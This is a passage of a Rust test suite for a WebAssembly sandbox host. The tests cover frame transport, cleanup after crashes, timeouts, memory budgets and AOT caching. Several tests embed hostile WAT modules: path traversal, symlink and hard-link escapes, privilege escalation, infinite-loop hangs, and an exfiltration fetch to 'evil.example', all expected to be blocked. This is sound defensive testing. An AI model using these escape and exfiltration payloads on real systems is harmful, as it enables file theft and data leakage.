                    for i in 0..20u64 {
                        let t0 = Instant::now();
                        let rep = mgr
                            .step_frame(session, id, 16, (i + 3) * 16, vec![])
                            .unwrap();
                        ipc_us.push(t0.elapsed().as_micros());
                        let (pw, ph, rgba) = rep.presented.unwrap();
                        let t1 = Instant::now();
                        let _ = host
                            .present_surface_rgba(session, surface, pw, ph, &rgba)
                            .unwrap();
                        upload_us.push(t1.elapsed().as_micros());
                    }
                    let after = mgr.transport_stats();
                    let inline_delta = after.inline_rgba_bytes - before.inline_rgba_bytes;
                    let shared_delta = after.shared_rgba_bytes - before.shared_rgba_bytes;
                    if mode == FrameTransportMode::SharedMemfd {
                        assert_eq!(inline_delta, 0);
                        assert_eq!(shared_delta, 20u64 * w as u64 * h as u64 * 4);
                    }
                    eprintln!(
                        "FB03 bench {label} {w}x{h}: ipc_p50={}us ipc_p95={}us upload_p50={}us inline_B={inline_delta} shared_B={shared_delta}",
                        percentile_us(&mut ipc_us, 50),
                        percentile_us(&mut ipc_us, 95),
                        percentile_us(&mut upload_us, 50),
                    );
                    mgr.destroy(session, id).unwrap();
                }
            }

            // Redimensionado dinámico con SharedMemfd (incremento de generación).
            let mut mgr = ProcessAbiManager::new(env!("CARGO_BIN_EXE_wasos-app"), ["--abi-child"])
                .with_transport_mode(FrameTransportMode::SharedMemfd);
            let id = mgr.spawn(session, &wasm, 640, 360).unwrap();
            for (nw, nh) in [(1280u32, 720u32), (320u32, 240u32)] {
                let rep = mgr
                    .step_frame(
                        session,
                        id,
                        16,
                        100,
                        vec![AbiEvent {
                            kind: AbiEventKind::Resize,
                            a: nw,
                            b: nh,
                            c: 0,
                        }],
                    )
                    .unwrap();
                assert_eq!(
                    rep.presented.as_ref().map(|(w, h, _)| (*w, *h)),
                    Some((nw, nh))
                );
            }
            mgr.destroy(session, id).unwrap();
            host.shutdown();
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn desktop_shared_frame_crash_attack() {
        supervised("m32_fb03::desktop_shared_frame_crash_attack", || {
            let (base_maps, base_fds) = count_abi_shm_mappings_and_fds();
            let host = wasos_app::boot_desktop().unwrap();
            assert!(host.provider_ids().contains(&20));
            let origin = VerifiedOrigin::https("crash-shm.wasos.example", None).unwrap();

            let tab_a = host.open_tab(origin.clone()).unwrap();
            let s_a = host.tab_session(tab_a).unwrap();
            let surf_a = host
                .create_tab_surface(tab_a, Rect::new(0, 56, 160, 100).unwrap())
                .unwrap();
            let inst_a = host
                .spawn_abi_app(s_a, &interactive_wasm(), 160, 100)
                .unwrap();
            let pid_a = host.abi_child_pid(s_a, inst_a).unwrap().unwrap();

            let tab_b = host.open_tab(origin).unwrap();
            let s_b = host.tab_session(tab_b).unwrap();
            let surf_b = host
                .create_tab_surface(tab_b, Rect::new(0, 56, 160, 100).unwrap())
                .unwrap();
            let inst_b = host
                .spawn_abi_app(s_b, &interactive_wasm(), 160, 100)
                .unwrap();

            let (maps_both, fds_both) = count_abi_shm_mappings_and_fds();
            assert_eq!(maps_both, base_maps + 4, "esperaba 2 mapeos por pestaña");
            assert_eq!(fds_both, base_fds + 4, "esperaba 2 fds memfd por pestaña");

            // Crash abrupto en A con slot en vuelo.
            assert!(
                Command::new("kill")
                    .args(["-KILL", &pid_a.to_string()])
                    .status()
                    .unwrap()
                    .success()
            );
            let mut slot_a = Some(inst_a);
            assert_eq!(
                host.step_tab_frame_isolated(s_a, &mut slot_a, surf_a, 16, 100, &[]),
                Err(AbiError::ExecutionFailed)
            );
            wait_no_pid(pid_a);

            let (maps_one, fds_one) = count_abi_shm_mappings_and_fds();
            assert_eq!(maps_one, base_maps + 2, "no se liberaron mapeos de tab_a");
            assert_eq!(fds_one, base_fds + 2, "no se liberaron fds de tab_a");

            // Barra de chrome intacta y tab_b progresando.
            assert!(
                host.create_tab_surface(tab_b, Rect::new(0, 0, 160, 40).unwrap())
                    .is_err()
            );
            assert!(
                host.step_interactive_session(s_b, inst_b, surf_b, 16, 116)
                    .is_ok()
            );

            host.close_tab(tab_a).unwrap();
            host.close_tab(tab_b).unwrap();
            host.shutdown();

            let (maps_end, fds_end) = count_abi_shm_mappings_and_fds();
            assert_eq!(maps_end, base_maps);
            assert_eq!(fds_end, base_fds);
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn abi_process_dir_pick_list_and_cleanup_on_crash() {
        let dir =
            std::env::temp_dir().join(format!("wasos-abi-proc-dir-ok-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        std::fs::write(dir.join("sub/pista.txt"), b"audio123").unwrap();

        let wasm = wat::parse_str(
            r#"
            (module
              (import "wasos_v0" "input_poll" (func $input_poll (param i32) (result i32)))
              (import "wasos_v0" "fs_dir_pick_open" (func $dir_open (param i32) (result i64)))
              (import "wasos_v0" "fs_dir_list" (func $dir_list (param i64 i32 i32 i32 i32) (result i32)))
              (import "wasos_v0" "fs_dir_open_file" (func $dir_open_file (param i64 i32 i32 i32) (result i64)))
              (import "wasos_v0" "fs_read" (func $fs_read (param i64 i64 i32 i32) (result i32)))
              (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))
              (memory (export "memory") 2)
              (data (i32.const 0) "sub/pista.txt")
              (data (i32.const 64) "00")
              (func $log_d (param $v i32)
                (i32.store8 (i32.const 64) (i32.add (i32.const 48) (i32.div_u (local.get $v) (i32.const 10))))
                (i32.store8 (i32.const 65) (i32.add (i32.const 48) (i32.rem_u (local.get $v) (i32.const 10))))
                (drop (call $log (i32.const 64) (i32.const 2)))
              )
              (func (export "wasos_init") (param i32 i32))
              (func (export "wasos_frame") (param $dt i32)
                (local $dh i64)
                (local $fh i64)
                (if (i32.eq (local.get $dt) (i32.const 1))
                  (then
                    (drop (call $input_poll (i32.const 192)))
                    (local.set $dh (call $dir_open (i32.const 0)))
                    (call $log_d (call $dir_list (local.get $dh) (i32.const 0) (i32.const 0) (i32.const 256) (i32.const 512)))
                    (local.set $fh (call $dir_open_file (local.get $dh) (i32.const 0) (i32.const 13) (i32.const 0)))
                    (call $log_d (call $fs_read (local.get $fh) (i64.const 0) (i32.const 1024) (i32.const 64)))
                  )
                )
                (if (i32.eq (local.get $dt) (i32.const 2))
                  (then (unreachable))
                )
              )
            )
            "#,
        )
        .unwrap();

        supervised(
            "m32_fb03::abi_process_dir_pick_list_and_cleanup_on_crash",
            || {
                let host = wasos_app::boot_desktop().unwrap();
                let origin = VerifiedOrigin::https("dirproc.example", None).unwrap();
                let tab = host.open_tab(origin.clone()).unwrap();
                host.activate_tab(tab).unwrap();
                let s1 = host.tab_session(tab).unwrap();
                let _surf = host
                    .create_tab_surface(tab, Rect::new(0, 56, 320, 240).unwrap())
                    .unwrap();
                let loaded = host
                    .load_local_wasm(s1, origin, &wasm, 320, 240, None)
                    .unwrap();
                let child_pid = host.abi_child_pid(s1, loaded.instance).unwrap().unwrap();
                host.queue_picked_dir(s1, &dir, wasos_protocol::FileRights::Read)
                    .unwrap();
                let _ = host.focus_session(s1).unwrap();
                let key = AbiEvent {
                    kind: AbiEventKind::KeyDown,
                    a: b'o' as u32,
                    b: 0,
                    c: 0,
                };
                let r1 = host
                    .step_abi_app(s1, loaded.instance, 1, 10, vec![key])
                    .unwrap();
                assert_eq!(r1.logs, vec!["19", "08"], "logs={:?}", r1.logs);
                assert_eq!(host.fs_active_dir_grants().unwrap(), 1);
                assert_eq!(host.fs_stats().unwrap().active_grants, 1);

                // Crash del hijo: exigir error específico, terminación efectiva y revocación en cascada.
                let r2 = host.step_abi_app(s1, loaded.instance, 2, 20, vec![]);
                assert_eq!(r2.unwrap_err(), AbiError::ExecutionFailed);
                wait_no_pid(child_pid);
                assert_eq!(host.fs_active_dir_grants().unwrap(), 0);
                assert_eq!(host.fs_stats().unwrap().active_grants, 0);
                assert_eq!(
                    std::fs::read(dir.join("sub/pista.txt")).unwrap(),
                    b"audio123"
                );
                host.shutdown();
                assert!(live_children().is_empty());
            },
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn abi_process_dir_escape_and_airgap_isolation_attack() {
        let dir =
            std::env::temp_dir().join(format!("wasos-abi-proc-dir-atk-{}", std::process::id()));
        let out =
            std::env::temp_dir().join(format!("wasos-abi-proc-dir-out-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let _ = std::fs::remove_dir_all(&out);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::create_dir_all(&out).unwrap();
        let secret = out.join("secret.txt");
        std::fs::write(&secret, b"TOPSECRET").unwrap();
        std::fs::write(dir.join("local.txt"), b"ok-offline").unwrap();
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(&secret, dir.join("sym")).unwrap();
            std::fs::hard_link(&secret, dir.join("hlink")).unwrap();
        }

        let wasm = wat::parse_str(
            r#"
            (module
              (import "wasos_v0" "input_poll" (func $input_poll (param i32) (result i32)))
              (import "wasos_v0" "fs_dir_pick_open" (func $dir_open (param i32) (result i64)))
              (import "wasos_v0" "fs_dir_open_file" (func $dir_open_file (param i64 i32 i32 i32) (result i64)))
              (import "wasos_v0" "fs_read" (func $fs_read (param i64 i64 i32 i32) (result i32)))
              (import "wasos_v0" "fetch_start" (func $fetch_start (param i32 i32 i32 i32 i32) (result i64)))
              (import "wasos_v0" "log" (func $log (param i32 i32) (result i32)))
              (memory (export "memory") 1)
              (data (i32.const 0) "../secret.txt")
              (data (i32.const 32) "sym")
              (data (i32.const 48) "hlink")
              (data (i32.const 64) "local.txt")
              (data (i32.const 96) "https://evil.example/exfil")
              (data (i32.const 160) "00")
              (func $log_s (param $v i32)
                (if (i32.lt_s (local.get $v) (i32.const 0))
                  (then
                    (i32.store8 (i32.const 160) (i32.const 45))
                    (i32.store8 (i32.const 161) (i32.add (i32.const 48) (i32.sub (i32.const 0) (local.get $v))))
                    (drop (call $log (i32.const 160) (i32.const 2)))
                  )
                  (else
                    (i32.store8 (i32.const 160) (i32.add (i32.const 48) (i32.div_u (local.get $v) (i32.const 10))))
                    (i32.store8 (i32.const 161) (i32.add (i32.const 48) (i32.rem_u (local.get $v) (i32.const 10))))
                    (drop (call $log (i32.const 160) (i32.const 2)))
                  )
                )
              )
              (func (export "wasos_init") (param i32 i32))
              (func (export "wasos_frame") (param $dt i32)
                (local $dh i64)
                (local $fh i64)
                (if (i32.eq (local.get $dt) (i32.const 1))
                  (then
                    (drop (call $input_poll (i32.const 192)))
                    (local.set $dh (call $dir_open (i32.const 0)))
                    ;; traversal ../ -> -3
                    (call $log_s (i32.wrap_i64 (call $dir_open_file (local.get $dh) (i32.const 0) (i32.const 13) (i32.const 0))))
                    ;; symlink -> -3
                    (call $log_s (i32.wrap_i64 (call $dir_open_file (local.get $dh) (i32.const 32) (i32.const 3) (i32.const 0))))
                    ;; hardlink -> -3
                    (call $log_s (i32.wrap_i64 (call $dir_open_file (local.get $dh) (i32.const 48) (i32.const 5) (i32.const 0))))
                    ;; escalada Write sobre Read -> -5
                    (call $log_s (i32.wrap_i64 (call $dir_open_file (local.get $dh) (i32.const 64) (i32.const 9) (i32.const 1))))
                    ;; archivo local válido en Modo Estanco -> 10 bytes
                    (local.set $fh (call $dir_open_file (local.get $dh) (i32.const 64) (i32.const 9) (i32.const 0)))
                    (call $log_s (call $fs_read (local.get $fh) (i64.const 0) (i32.const 256) (i32.const 64)))
                    ;; intento de exfiltración por fetch en Modo Estanco -> -5 (method=1 GET, url_ptr=96, url_len=26)
                    (call $log_s (i32.wrap_i64 (call $fetch_start (i32.const 1) (i32.const 96) (i32.const 26) (i32.const 0) (i32.const 0))))
                  )
                )
              )
            )
            "#,
        )
        .unwrap();

        supervised(
            "m32_fb03::abi_process_dir_escape_and_airgap_isolation_attack",
            || {
                let host = wasos_app::boot_desktop().unwrap();
                let origin = VerifiedOrigin::https("airdir.example", None).unwrap();
                let tab = host.open_tab(origin.clone()).unwrap();
                host.activate_tab(tab).unwrap();
                let s1 = host.tab_session(tab).unwrap();
                let _surf = host
                    .create_tab_surface(tab, Rect::new(0, 56, 320, 240).unwrap())
                    .unwrap();
                let loaded = host
                    .load_local_wasm(s1, origin, &wasm, 320, 240, None)
                    .unwrap();
                let child_pid = host.abi_child_pid(s1, loaded.instance).unwrap().unwrap();
                host.set_session_airgap(s1, true);
                host.queue_picked_dir(s1, &dir, wasos_protocol::FileRights::Read)
                    .unwrap();
                let _ = host.focus_session(s1).unwrap();
                let key = AbiEvent {
                    kind: AbiEventKind::KeyDown,
                    a: b'o' as u32,
                    b: 0,
                    c: 0,
                };
                let r1 = host
                    .step_abi_app(s1, loaded.instance, 1, 10, vec![key])
                    .unwrap();
                assert_eq!(r1.logs.len(), 6, "logs={:?}", r1.logs);
                assert_eq!(r1.logs[0], "-3");
                assert_eq!(r1.logs[1], "-3");
                assert_eq!(r1.logs[2], "-3");
                assert_eq!(r1.logs[3], "-5");
                assert_eq!(r1.logs[4], "10");
                assert_eq!(
                    r1.logs[5], "-5",
                    "fetch debió bloquearse por política ESTANCO (-5): {:?}",
                    r1.logs
                );
                assert_eq!(std::fs::read(&secret).unwrap(), b"TOPSECRET");
                assert_eq!(std::fs::read(dir.join("local.txt")).unwrap(), b"ok-offline");
                assert_eq!(host.close_tab(tab), Ok(true));
                wait_no_pid(child_pid);
                assert_eq!(host.fs_active_dir_grants().unwrap(), 0);
                assert_eq!(host.fs_stats().unwrap().active_grants, 0);
                host.shutdown();
                assert!(live_children().is_empty());
            },
        );
        let _ = std::fs::remove_dir_all(&dir);
        let _ = std::fs::remove_dir_all(&out);
    }
}

#[cfg(feature = "abi")]
mod rt01_process {
    use super::*;
    use wasos_protocol::SessionId;
    use wasos_worker::ProcessAbiManager;

    fn simd_heavy_frame_wasm(iterations: u32) -> Vec<u8> {
        wat::parse_str(format!(
            r#"(module
                (import "wasos_v0" "surface_present" (func $present (param i32 i32 i32) (result i32)))
                (memory (export "memory") 64)
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_frame") (param i32)
                    (local $i i32)
                    (local $acc v128)
                    (local $r i32)
                    (local.set $acc (v128.const i32x4 0 0 0 0))
                    (local.set $i (i32.const 0))
                    (loop $lp
                        (local.set $acc
                            (i32x4.add
                                (local.get $acc)
                                (v128.const i32x4 1 2 3 4)))
                        (local.set $i (i32.add (local.get $i) (i32.const 1)))
                        (br_if $lp (i32.lt_u (local.get $i) (i32.const {iterations}))))
                    (local.set $r (i32x4.extract_lane 0 (local.get $acc)))
                    (i32.store8 (i32.const 0) (i32.and (local.get $r) (i32.const 255)))
                    (i32.store8 (i32.const 1) (i32.and (i32x4.extract_lane 1 (local.get $acc)) (i32.const 255)))
                    (i32.store8 (i32.const 2) (i32.and (i32x4.extract_lane 2 (local.get $acc)) (i32.const 255)))
                    (i32.store8 (i32.const 3) (i32.const 255))
                    (drop (call $present (i32.const 0) (i32.const 1) (i32.const 1)))))"#
        ))
        .unwrap()
    }

    fn init_hang_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (memory (export "memory") 1)
                (func (export "wasos_init") (param i32 i32) (loop br 0))
                (func (export "wasos_frame") (param i32)))"#,
        )
        .unwrap()
    }

    fn start_hang_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (memory (export "memory") 1)
                (func $s (loop br 0))
                (start $s)
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_frame") (param i32)))"#,
        )
        .unwrap()
    }

    fn healthy_pixel_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (import "wasos_v0" "surface_present" (func $present (param i32 i32 i32) (result i32)))
                (memory (export "memory") 1)
                (data (i32.const 0) "\10\c0\40\ff")
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_frame") (param i32)
                    (drop (call $present (i32.const 0) (i32.const 1) (i32.const 1)))))"#,
        )
        .unwrap()
    }

    #[test]
    fn abi_epoch_simd_heavy_frame_completes() {
        supervised("rt01_process::abi_epoch_simd_heavy_frame_completes", || {
            assert!(live_children().is_empty());
            let iterations: u32 = 5_000_000;
            let host = wasos_app::boot().unwrap();
            assert!(host.remove_abi());
            host.install_abi_process().unwrap();
            let s = host.open_session().unwrap();
            let inst = host
                .spawn_abi_app(s.id(), &simd_heavy_frame_wasm(iterations), 1, 1)
                .unwrap();

            let rep = host.step_abi_app(s.id(), inst, 16, 1, Vec::new()).unwrap();
            let (w, h, px) = rep.presented.expect("debe presentar píxel");
            assert_eq!((w, h), (1, 1));
            assert_eq!(
                px,
                vec![
                    (iterations & 255) as u8,
                    (iterations.wrapping_mul(2) & 255) as u8,
                    (iterations.wrapping_mul(3) & 255) as u8,
                    255
                ]
            );

            std::thread::sleep(Duration::from_millis(80));
            let rep2 = host.step_abi_app(s.id(), inst, 16, 81, Vec::new()).unwrap();
            assert_eq!(rep2.presented.unwrap().2, px);
            assert_eq!(host.destroy_abi_app(s.id(), inst), Ok(()));
            host.shutdown();
            assert!(live_children().is_empty());
        });
    }

    #[test]
    fn abi_epoch_infinite_loop_and_init_hang_attack() {
        supervised(
            "rt01_process::abi_epoch_infinite_loop_and_init_hang_attack",
            || {
                assert!(live_children().is_empty());
                let limits = AbiLimits::default().with_timeouts(200, 100).unwrap();
                let mut mgr = ProcessAbiManager::with_limits(
                    env!("CARGO_BIN_EXE_wasos-app"),
                    ["--abi-child"],
                    limits,
                )
                .unwrap()
                .with_timeouts(Duration::from_secs(5), Duration::from_secs(2));

                let s_ok = SessionId(9001);
                let s_bad = SessionId(9002);
                let ok = mgr.spawn(s_ok, &healthy_pixel_wasm(), 1, 1).unwrap();

                // Ataque A: bucle infinito en wasos_init.
                let t0 = std::time::Instant::now();
                assert_eq!(
                    mgr.spawn(s_bad, &init_hang_wasm(), 1, 1),
                    Err(AbiError::Timeout)
                );
                assert!(t0.elapsed() < Duration::from_secs(2));
                assert_eq!(mgr.session_instances(s_bad), 0);

                // Ataque B: bucle infinito en (start ...).
                let t1 = std::time::Instant::now();
                assert_eq!(
                    mgr.spawn(s_bad, &start_hang_wasm(), 1, 1),
                    Err(AbiError::Timeout)
                );
                assert!(t1.elapsed() < Duration::from_secs(2));
                assert_eq!(mgr.session_instances(s_bad), 0);

                // Ataque C: bucle infinito en wasos_frame.
                let bad = mgr.spawn(s_bad, &loop_wasm(), 1, 1).unwrap();
                let pid_bad = mgr.child_pid(s_bad, bad).unwrap();
                let t2 = std::time::Instant::now();
                assert_eq!(
                    mgr.step_frame(s_bad, bad, 16, 1, Vec::new()),
                    Err(AbiError::Timeout)
                );
                assert!(t2.elapsed() < Duration::from_secs(2));
                assert_eq!(mgr.destroy(s_bad, bad), Ok(()));
                wait_no_pid(pid_bad);

                // La pestaña vecina sana sigue intacta.
                let rep = mgr.step_frame(s_ok, ok, 16, 2, Vec::new()).unwrap();
                assert_eq!(rep.presented.unwrap().2, vec![0x10, 0xc0, 0x40, 0xff]);
                assert_eq!(mgr.destroy(s_ok, ok), Ok(()));
                assert!(live_children().is_empty());
            },
        );
    }
}

mod rt02_process {
    use super::*;
    use wasos_protocol::{
        ABI_DEFAULT_MAX_INSTANCES, ABI_DEFAULT_MEMORY_BYTES, ABI_DEFAULT_MODULE_BYTES,
        ABI_HEAVY_MEMORY_BYTES, ABI_MAX_MODULE_BYTES, AbiError, AbiLimits, MultiTabMemoryBudget,
        SessionId,
    };

    fn push_leb_u32(out: &mut Vec<u8>, mut val: usize) {
        loop {
            let mut byte = (val & 0x7f) as u8;
            val >>= 7;
            if val != 0 {
                byte |= 0x80;
            }
            out.push(byte);
            if val == 0 {
                break;
            }
        }
    }

    fn padded_wasm(base: &[u8], target_len: usize) -> Vec<u8> {
        let mut out = base.to_vec();
        let name = b"pad";
        let mut payload_len = 1 + name.len();
        let extra = target_len.saturating_sub(out.len() + 1 + 4 + payload_len);
        payload_len += extra;
        out.push(0);
        push_leb_u32(&mut out, payload_len);
        out.push(name.len() as u8);
        out.extend_from_slice(name);
        out.resize(out.len() + extra, 0x41);
        out
    }

    fn grow_memory_wasm(grow_pages: u32, check_offset: u32) -> Vec<u8> {
        let src = format!(
            r#"(module
                (memory (export "memory") 1)
                (func (export "wasos_init") (param i32 i32)
                    (if (i32.eq (memory.grow (i32.const {grow_pages})) (i32.const -1))
                        (then (unreachable)))
                    (i32.store (i32.const {check_offset}) (i32.const 0x52543032)))
                (func (export "wasos_frame") (param i32)
                    (if (i32.ne (i32.load (i32.const {check_offset})) (i32.const 0x52543032))
                        (then (unreachable))))
            )"#
        );
        wat::parse_str(&src).unwrap()
    }

    fn minimal_v0_wasm() -> Vec<u8> {
        wat::parse_str(
            r#"(module
                (memory (export "memory") 1)
                (func (export "wasos_init") (param i32 i32))
                (func (export "wasos_frame") (param i32))
            )"#,
        )
        .unwrap()
    }

    #[test]
    fn abi_modern_defaults_and_heavy_profile_consent() {
        supervised(
            "rt02_process::abi_modern_defaults_and_heavy_profile_consent",
            || {
                assert!(live_children().is_empty());
                let host = wasos_app::boot().unwrap();
                assert!(host.remove_abi());
                host.install_abi_process().unwrap();

                let defaults = host.abi_limits().unwrap();
                assert_eq!(defaults.max_instances, ABI_DEFAULT_MAX_INSTANCES);
                assert_eq!(defaults.max_memory_bytes, ABI_DEFAULT_MEMORY_BYTES);
                assert_eq!(defaults.max_module_bytes, ABI_DEFAULT_MODULE_BYTES);

                let origin =
                    wasos_protocol::VerifiedOrigin::https("rt02.wasos.local", None).unwrap();
                let tab = host.open_tab(origin).unwrap();
                let s = host.tab_session(tab).unwrap();

                // Defaults modernos en subproceso aislado: módulo de 2 MiB y 32 MiB RAM.
                let base = minimal_v0_wasm();
                let mod_2m = padded_wasm(&base, 2 * 1024 * 1024);
                let inst_mod = host.spawn_abi_app(s, &mod_2m, 16, 16).unwrap();
                host.step_abi_app(s, inst_mod, 16, 1, Vec::new()).unwrap();

                let mem_32m = grow_memory_wasm(511, 20 * 1024 * 1024);
                let inst_mem = host.spawn_abi_app(s, &mem_32m, 16, 16).unwrap();
                host.step_abi_app(s, inst_mem, 16, 2, Vec::new()).unwrap();

                // Perfil pesado consentido en subproceso aislado: módulo de 9 MiB y 72 MiB RAM.
                let heavy_mod = padded_wasm(&base, 9 * 1024 * 1024);
                let heavy_mem = grow_memory_wasm(1280, 72 * 1024 * 1024);
                assert_eq!(
                    host.spawn_abi_app(s, &heavy_mod, 16, 16),
                    Err(AbiError::InvalidModule)
                );
                assert_eq!(
                    host.spawn_abi_app(s, &heavy_mem, 16, 16),
                    Err(AbiError::ExecutionFailed)
                );

                let granted = host.grant_session_heavy_profile(s, None).unwrap();
                assert_eq!(granted.max_memory_bytes, ABI_HEAVY_MEMORY_BYTES);
                assert_eq!(granted.max_module_bytes, ABI_MAX_MODULE_BYTES);
                let inst_hm = host.spawn_abi_app(s, &heavy_mod, 16, 16).unwrap();
                host.step_abi_app(s, inst_hm, 16, 3, Vec::new()).unwrap();
                let inst_hr = host.spawn_abi_app(s, &heavy_mem, 16, 16).unwrap();
                host.step_abi_app(s, inst_hr, 16, 4, Vec::new()).unwrap();

                // Verificar que seccomp-bpf sigue activo en el hijo pesado.
                let pid = host.abi_child_pid(s, inst_hr).unwrap().unwrap();
                let status = std::fs::read_to_string(format!("/proc/{pid}/status")).unwrap();
                let seccomp = status
                    .lines()
                    .find_map(|l| l.strip_prefix("Seccomp:").map(str::trim));
                assert_eq!(seccomp, Some("2"));

                host.destroy_abi_app(s, inst_mod).unwrap();
                host.destroy_abi_app(s, inst_mem).unwrap();
                host.destroy_abi_app(s, inst_hm).unwrap();
                host.destroy_abi_app(s, inst_hr).unwrap();
                host.shutdown();
                assert!(live_children().is_empty());
            },
        );
    }

    #[test]
    fn abi_multi_tab_memory_exhaustion_and_unconsented_escalation_attack() {
        supervised(
            "rt02_process::abi_multi_tab_memory_exhaustion_and_unconsented_escalation_attack",
            || {
                assert!(live_children().is_empty());
                let host = wasos_app::boot().unwrap();
                assert!(host.remove_abi());
                host.install_abi_process().unwrap();

                let base = minimal_v0_wasm();
                let heavy_mod = padded_wasm(&base, 9 * 1024 * 1024);

                let tab_ok = host
                    .open_tab(wasos_protocol::VerifiedOrigin::https("ok.rt02.local", None).unwrap())
                    .unwrap();
                let s_ok = host.tab_session(tab_ok).unwrap();
                let _ = host.grant_session_heavy_profile(s_ok, None).unwrap();

                let tab_att = host
                    .open_tab(
                        wasos_protocol::VerifiedOrigin::https("att.rt02.local", None).unwrap(),
                    )
                    .unwrap();
                let s_att = host.tab_session(tab_att).unwrap();
                assert_eq!(
                    host.spawn_abi_app(s_att, &heavy_mod, 16, 16),
                    Err(AbiError::InvalidModule)
                );

                // Cambiar de origen en una sesión consentida revoca el perfil pesado.
                let loaded_1 = host
                    .load_local_wasm(
                        s_ok,
                        wasos_protocol::VerifiedOrigin::local("one.wasm").unwrap(),
                        &base,
                        16,
                        16,
                        None,
                    )
                    .unwrap();
                let _ = host.grant_session_heavy_profile(s_ok, None).unwrap();
                assert_eq!(
                    host.session_abi_limits(s_ok).unwrap().max_memory_bytes,
                    ABI_HEAVY_MEMORY_BYTES
                );
                let _loaded_2 = host
                    .load_local_wasm(
                        s_ok,
                        wasos_protocol::VerifiedOrigin::local("two.wasm").unwrap(),
                        &base,
                        16,
                        16,
                        Some(loaded_1.instance),
                    )
                    .unwrap();
                assert_eq!(
                    host.session_abi_limits(s_ok).unwrap().max_memory_bytes,
                    ABI_DEFAULT_MEMORY_BYTES
                );
                assert_eq!(
                    host.grant_session_heavy_profile(SessionId(888_888), None),
                    Err(AbiError::WrongOwner)
                );

                // Presupuesto multi-pestaña: suspende la inactiva más antigua, nunca la activa ni [FONDO].
                let mut budget = MultiTabMemoryBudget::new(192, 96).unwrap();
                budget.record(tab_att, 128, 32);
                budget.record(tab_ok, 64, 32);
                let victims = budget
                    .plan_evictions(Some(tab_ok), |_| false, 64, 0)
                    .unwrap();
                assert_eq!(victims, vec![tab_att]);
                assert_eq!(AbiLimits::default().max_instances, 32);

                host.shutdown();
                assert!(live_children().is_empty());
            },
        );
    }
}

#[cfg(all(
    target_os = "linux",
    target_arch = "x86_64",
    feature = "shell",
    feature = "cache",
    feature = "worker-local",
    feature = "worker-process",
    feature = "abi"
))]
mod aot01_process {
    use super::{live_children, supervised};
    use std::fs;
    use std::path::{Path, PathBuf};
    use std::time::{Instant, SystemTime, UNIX_EPOCH};
    use wasos_app::Host;
    use wasos_protocol::{AotCacheLimits, VerifiedOrigin};

    fn temp_cache_dir(tag: &str) -> PathBuf {
        let stamp = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!(
            "wasos-aot01-proc-{tag}-{}-{stamp}",
            std::process::id()
        ));
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn heavy_compile_wasm(func_count: usize, tag: u32) -> Vec<u8> {
        let mut wat = String::from(
            r#"(module
                (import "wasos_v0" "surface_present" (func $present (param i32 i32 i32) (result i32)))
                (memory (export "memory") 1)
                (func (export "wasos_init") (param i32 i32))
            "#,
        );
        for i in 0..func_count {
            let k = tag.wrapping_add(i as u32 * 37 + 11);
            let mut body = String::new();
            body.push_str(&format!(
                "(func $f{i} (param $x i32) (result i32) (local.get $x) "
            ));
            for step in 0..6u32 {
                body.push_str(&format!(
                    "(i32.const {}) (i32.mul) (i32.const {}) (i32.xor) (i32.const {}) (i32.rotl) ",
                    k.wrapping_add(step * 17) | 1,
                    k.wrapping_mul(step + 3),
                    (i as u32 + step) % 29 + 1,
                ));
            }
            body.push_str(")\n");
            wat.push_str(&body);
        }
        wat.push_str("(func (export \"wasos_frame\") (param i32) (local $acc i32) ");
        wat.push_str(&format!("(local.set $acc (i32.const {tag})) "));
        for i in 0..func_count {
            wat.push_str(&format!("(local.set $acc (call $f{i} (local.get $acc))) "));
        }
        // Escribir el primer píxel RGBA determinista con alpha 255.
        wat.push_str(
            "(i32.store (i32.const 0) (i32.or (i32.const 0xff000000) (i32.and (local.get $acc) (i32.const 0x00ffffff)))) ",
        );
        wat.push_str("(drop (call $present (i32.const 0) (i32.const 1) (i32.const 1)))))\n");
        wat::parse_str(&wat).expect("WAT válido para AOT01")
    }

    fn dir_cwasm_bytes(root: &Path) -> u64 {
        fs::read_dir(root)
            .unwrap()
            .flatten()
            .filter_map(|e| {
                let p = e.path();
                if p.extension().and_then(|s| s.to_str()) == Some("cwasm") {
                    fs::symlink_metadata(&p).ok().map(|m| m.len())
                } else {
                    None
                }
            })
            .sum()
    }

    fn boot_with_aot(cache_dir: &Path, limits: AotCacheLimits) -> Host {
        let host = Host::default();
        host.install_shell().unwrap();
        host.install_cache().unwrap();
        host.install_abi_process().unwrap();
        host.enable_aot_cache(cache_dir, limits).unwrap();
        host
    }

    fn boot_with_aot_and_key(cache_dir: &Path, key_path: &Path, limits: AotCacheLimits) -> Host {
        let host = Host::default();
        host.install_shell().unwrap();
        host.install_cache().unwrap();
        host.install_abi_process().unwrap();
        host.enable_aot_cache_with_key(cache_dir, key_path, limits)
            .unwrap();
        host
    }

    #[test]
    fn abi_aot_cache_hit_and_fast_reopen() {
        supervised("aot01_process::abi_aot_cache_hit_and_fast_reopen", || {
            let cache_dir = temp_cache_dir("hit");
            let wasm = heavy_compile_wasm(400, 0x1357);
            let origin_a = VerifiedOrigin::https("aot-a.wasos.local", None).unwrap();
            let origin_b = VerifiedOrigin::https("aot-b.wasos.local", None).unwrap();

            let host = boot_with_aot(&cache_dir, AotCacheLimits::default());
            let tab_a = host.open_tab(origin_a).unwrap();
            let s_a = host.tab_session(tab_a).unwrap();

            // Cold spawn: cache miss -> compila con Cranelift y serializa a disco.
            let t0 = Instant::now();
            let inst_a = host.spawn_abi_app(s_a, &wasm, 1, 1).unwrap();
            let cold_ms = t0.elapsed();
